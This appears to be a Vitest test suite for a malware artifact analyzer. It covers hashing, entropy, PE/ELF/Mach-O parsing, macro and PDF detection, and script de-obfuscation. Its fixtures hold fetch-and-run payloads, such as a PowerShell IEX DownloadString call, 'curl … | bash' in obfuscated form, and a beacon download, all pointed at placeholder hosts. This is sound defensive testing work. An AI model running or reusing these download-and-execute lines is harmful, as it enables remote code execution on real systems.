import { describe, expect, it } from 'vitest';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { deflateSync, gzipSync, strToU8, zipSync } from 'fflate';
import {
  analyzeBinaryOrFile,
  analyzeFileWithProgress,
  analyzePastedText,
  bruteforceSingleByteXor,
  calcEntropy,
  computeMD5,
  computeSHA1,
  computeSHA256,
  createDemoMacOSMachO,
  createDemoObfuscatedPowerShell,
  createDemoWindowsPE,
  detectScriptLanguage,
  MAX_BROWSER_FILE_BYTES,
  runDeobfuscationPipeline,
} from '../artifactAnalyzer';

describe('Pure-JS Cryptographic Hashes (file:// safe, zero crypto.subtle)', () => {
  const vectors: Array<{ name: string; bytes: Uint8Array }> = [
    { name: 'empty', bytes: new Uint8Array(0) },
    { name: 'abc', bytes: strToU8('abc') },
    { name: 'unicode + long text', bytes: strToU8('BloodDog 安全分析测试! '.repeat(77)) },
    {
      name: '64KB binary payload',
      bytes: Uint8Array.from({ length: 65536 }, (_, i) => (i * 31 + 17) & 0xff),
    },
  ];

  for (const v of vectors) {
    it(`matches Node crypto MD5 / SHA-1 / SHA-256 for ${v.name}`, () => {
      expect(computeMD5(v.bytes)).toBe(createHash('md5').update(v.bytes).digest('hex'));
      expect(computeSHA1(v.bytes)).toBe(createHash('sha1').update(v.bytes).digest('hex'));
      expect(computeSHA256(v.bytes)).toBe(createHash('sha256').update(v.bytes).digest('hex'));
    });
  }
});

describe('Shannon Entropy Engine', () => {
  it('computes 0.00 for uniform zeros and 8.00 for uniformly distributed 256 bytes', () => {
    expect(calcEntropy(new Uint8Array(1024))).toBe(0);
    const uniform = Uint8Array.from({ length: 256 * 8 }, (_, i) => i % 256);
    expect(calcEntropy(uniform)).toBe(8);
  });
});

describe('Windows PE / PE+ Binary Parser', () => {
  it('parses PE64 headers, sections, RWX/entropy alerts, suspicious APIs, PDB path & IOCs', () => {
    const sample = createDemoWindowsPE();
    const res = analyzeBinaryOrFile(sample.name, sample.bytes, 'file');

    expect(res.format).toBe('PE');
    expect(res.binary?.platform).toBe('Windows');
    expect(res.binary?.formatLabel).toBe('PE32+ (64-bit)');
    expect(res.binary?.architecture).toBe('x64 (AMD64)');
    expect(res.binary?.sections.map((s) => s.name)).toEqual(['.text', '.rdata', 'UPX1', '.rsrc']);

    const upxSec = res.binary?.sections.find((s) => s.name === 'UPX1');
    expect(upxSec?.permissions).toBe('RWX');
    expect(upxSec?.entropy).toBeGreaterThan(7.0);

    const apiNames = res.binary?.suspiciousApis.map((a) => a.api) || [];
    expect(apiNames).toContain('VirtualAllocEx');
    expect(apiNames).toContain('WriteProcessMemory');
    expect(apiNames).toContain('CreateRemoteThread');
    expect(apiNames).toContain('IsDebuggerPresent');

    expect(res.binary?.pdbPath).toContain('BeaconLoader');
    expect(res.iocs.publicIps).toContain('198.51.100.23');
    expect(res.verdict).toBe('malicious');
    expect(res.riskScore).toBeGreaterThanOrEqual(65);
  });

  it('detects extension spoofing when a Windows PE is disguised as .pdf', () => {
    const sample = createDemoWindowsPE();
    const res = analyzeBinaryOrFile('Q4_Invoice_2025.pdf', sample.bytes, 'file');
    expect(res.extensionMismatch).toBeDefined();
    expect(res.findings.some((f) => f.id === 'ext_mismatch' && f.severity === 'critical')).toBe(
      true,
    );
  });

  it('extracts X.509 CN / O / dates from PE Authenticode Security Directory', () => {
    const sample = createDemoWindowsPE();
    // Append a minimal synthetic DER certificate block containing CN & O OIDs + UTCTime
    const cnBytes = strToU8('EvilCorp Code Signing');
    const oBytes = strToU8('EvilCorp Ltd');
    const utcBytes = strToU8('260101000000Z');
    const der = new Uint8Array([
      // WIN_CERTIFICATE 8-byte header
      0x40, 0x00, 0x00, 0x00, 0x00, 0x02, 0x02, 0x00,
      // OID 2.5.4.3 (CN) + PrintableString
      0x06, 0x03, 0x55, 0x04, 0x03, 0x13, cnBytes.length, ...cnBytes,
      // OID 2.5.4.10 (O) + UTF8String
      0x06, 0x03, 0x55, 0x04, 0x0a, 0x0c, oBytes.length, ...oBytes,
      // UTCTime
      0x17, utcBytes.length, ...utcBytes,
    ]);
    const combined = new Uint8Array(sample.bytes.length + der.length);
    combined.set(sample.bytes);
    combined.set(der, sample.bytes.length);
    const dv = new DataView(combined.buffer);
    // DataDirectory[4] (Security Dir) = optOffset(0x98) + 112 + 4*8 = 0x98 + 144
    dv.setUint32(0x98 + 112 + 32, sample.bytes.length, true);
    dv.setUint32(0x98 + 112 + 36, der.length, true);

    const res = analyzeBinaryOrFile('signed_test.exe', combined, 'file');
    expect(res.binary?.signature.signed).toBe(true);
    expect(res.binary?.signature.subjects).toContain('CN=EvilCorp Code Signing');
    expect(res.binary?.signature.subjects).toContain('O=EvilCorp Ltd');
    expect(res.binary?.signature.dates).toContain('2026-01-01 00:00 UTC');
  });
});

describe('Linux ELF Binary Parser', () => {
  it('accurately parses a real Linux system ELF64 executable (/bin/ls or /usr/bin/env)', () => {
    let target = '/usr/bin/env';
    let bytes: Uint8Array;
    try {
      bytes = new Uint8Array(readFileSync(target));
    } catch {
      target = '/bin/sh';
      bytes = new Uint8Array(readFileSync(target));
    }
    const res = analyzeBinaryOrFile('env', bytes, 'file');
    expect(res.format).toBe('ELF');
    expect(res.binary?.platform).toBe('Linux');
    expect(res.binary?.formatLabel).toContain('ELF64');
    expect(res.binary?.sections.length).toBeGreaterThan(5);
    expect(res.binary?.libraries.some((l) => l.name.includes('libc'))).toBe(true);
    expect(res.binary?.mitigations.find((m) => m.name === 'NX / DEP')?.enabled).toBe(true);
  });
});

describe('macOS Mach-O & Universal Fat Binary Parser', () => {
  it('parses ARM64 Mach-O, dylibs, Ad-Hoc CodeDirectory & Entitlements XML', () => {
    const sample = createDemoMacOSMachO();
    const res = analyzeBinaryOrFile(sample.name, sample.bytes, 'file');

    expect(res.format).toBe('Mach-O');
    expect(res.binary?.platform).toBe('macOS');
    expect(res.binary?.architecture).toContain('ARM64');
    expect(res.binary?.libraries.map((l) => l.name)).toContain(
      '/System/Library/Frameworks/Security.framework/Versions/A/Security',
    );
    expect(res.binary?.signature.signed).toBe(true);
    expect(res.binary?.signature.identifier).toBe('com.apple.system.syncd-helper');
    expect(res.binary?.signature.flags).toContain('Ad-Hoc 临时自签');
    expect(res.binary?.signature.entitlementsXml).toContain('com.apple.security.get-task-allow');
    expect(res.binary?.signature.riskyEntitlements?.length).toBeGreaterThanOrEqual(2);
    expect(res.findings.some((f) => f.id === 'macho_adhoc')).toBe(true);
    expect(res.findings.some((f) => f.id === 'macho_dylib')).toBe(true);
  });

  it('parses macOS Universal Fat binary (0xCAFEBABE) with multiple architectures', () => {
    const slice = createDemoMacOSMachO().bytes;
    const fatHeaderLen = 8 + 2 * 20; // 2 arch entries
    const fat = new Uint8Array(fatHeaderLen + slice.length);
    const dv = new DataView(fat.buffer);
    dv.setUint32(0, 0xcafebabe, false); // FAT_MAGIC (Big-Endian)
    dv.setUint32(4, 2, false); // 2 architectures
    // Arch 0: ARM64 pointing to slice
    dv.setUint32(8, 0x0100000c, false);
    dv.setUint32(16, fatHeaderLen, false);
    dv.setUint32(20, slice.length, false);
    // Arch 1: x86_64
    dv.setUint32(28, 0x01000007, false);
    dv.setUint32(36, fatHeaderLen, false);
    dv.setUint32(40, slice.length, false);
    fat.set(slice, fatHeaderLen);

    const res = analyzeBinaryOrFile('universal_implant', fat, 'file');
    expect(res.format).toBe('Mach-O');
    expect(res.binary?.fatArchitectures).toEqual([
      'ARM64 (Apple Silicon)',
      'x86_64 (Intel)',
    ]);
  });
});

describe('Archive (ZIP / Office Macro) & PDF Inspection', () => {
  it('flags VBA macros and double-extension payloads inside ZIP/Office archives', () => {
    const archive = zipSync({
      'word/document.xml': strToU8('<w:document/>'),
      'word/vbaProject.bin': strToU8('VBA_MACRO_PAYLOAD'),
      'Invoice.pdf.exe': strToU8('MZ_FAKE_EXEC'),
    });
    const res = analyzeBinaryOrFile('salary_2025.docm', archive, 'file');
    expect(res.format).toBe('Office');
    expect(res.archiveEntries?.length).toBe(3);
    expect(res.findings.some((f) => f.id === 'office_vba' && f.severity === 'critical')).toBe(true);
  });

  it('rejects oversized files (> 80 MB) safely without allocating memory & reports async progress', async () => {
    // Simulate an oversized File object (> MAX_BROWSER_FILE_BYTES)
    const hugeFakeFile = {
      name: 'huge_disk_image.iso',
      size: MAX_BROWSER_FILE_BYTES + 1024,
      arrayBuffer: async () => new ArrayBuffer(0),
    } as unknown as File;

    await expect(analyzeFileWithProgress(hugeFakeFile)).rejects.toThrow(/80 MB/);

    const sample = createDemoWindowsPE();
    const stages: number[] = [];
    const realFile = new File([sample.bytes], sample.name);
    const out = await analyzeFileWithProgress(realFile, (p) => stages.push(p.percent));
    expect(out.format).toBe('PE');
    expect(stages[stages.length - 1]).toBe(100);
  });

  it('detects active /JavaScript and /OpenAction indicators in PDF files', () => {
    const pdf = strToU8('%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj');
    const res = analyzeBinaryOrFile('phish.pdf', pdf, 'file');
    expect(res.format).toBe('PDF');
    expect(res.pdfIndicators).toContain('/JavaScript');
    expect(res.pdfIndicators).toContain('/OpenAction');
    expect(res.findings.some((f) => f.id === 'pdf_active')).toBe(true);
  });
});

describe('Multi-Layer Script De-obfuscation & XOR Brute-Forcer', () => {
  it('unwraps 4-layer obfuscated PowerShell (backtick -> -enc -> -f -> concat)', () => {
    const raw = createDemoObfuscatedPowerShell();
    const res = analyzePastedText(raw, 'obf.ps1');
    expect(res.scriptLanguage).toBe('PowerShell');
    expect(res.deobfuscation.layers.length).toBeGreaterThanOrEqual(3);
    expect(res.deobfuscation.finalText).toContain('http://198.51.100.23:8080/stage2.ps1');
    expect(res.deobfuscation.finalText).toContain('New-Object');
    expect(res.iocs.publicIps).toContain('198.51.100.23');
    expect(res.verdict).toBe('malicious');
  });

  it('decompresses PowerShell FromBase64String + GzipStream & DeflateStream payloads', () => {
    const payload = 'IEX(New-Object Net.WebClient).DownloadString("http://203.0.113.9/a.ps1")';
    const gzB64 = Buffer.from(gzipSync(strToU8(payload))).toString('base64');
    const gzScript = `[IO.Compression.GzipStream]::new([IO.MemoryStream][Convert]::FromBase64String('${gzB64}'),0)`;
    const r1 = runDeobfuscationPipeline(gzScript);
    expect(r1.finalText).toBe(payload);

    const defB64 = Buffer.from(deflateSync(strToU8(payload))).toString('base64');
    const defScript = `[IO.Compression.DeflateStream]::new([IO.MemoryStream][Convert]::FromBase64String('${defB64}'),0)`;
    const r2 = runDeobfuscationPipeline(defScript);
    expect(r2.finalText).toBe(payload);
  });

  it('decodes Bash ANSI-C hex escapes, ${IFS}, and piped base64 -d', () => {
    const cmd = `$'\\x63\\x75\\x72\\x6c'\${IFS}http://198.51.100.23/p.sh\${IFS}|\${IFS}bash`;
    expect(detectScriptLanguage(cmd)).toBe('Bash / Shell');
    const out = runDeobfuscationPipeline(cmd);
    expect(out.finalText).toBe('curl http://198.51.100.23/p.sh | bash');
  });

  it('recovers single-byte XOR key via bruteforceSingleByteXor', () => {
    const clear = strToU8(
      'powershell.exe -NoP -c Invoke-WebRequest http://198.51.100.23:8443/beacon.bin',
    );
    const key = 0x5a;
    const encrypted = Uint8Array.from(clear, (b) => b ^ key);
    const cands = bruteforceSingleByteXor(encrypted, 5);
    expect(cands.length).toBeGreaterThan(0);
    expect(cands[0].keyHex).toBe('0x5A');
    expect(cands[0].preview).toContain('http://198.51.100.23:8443/beacon.bin');
  });
});
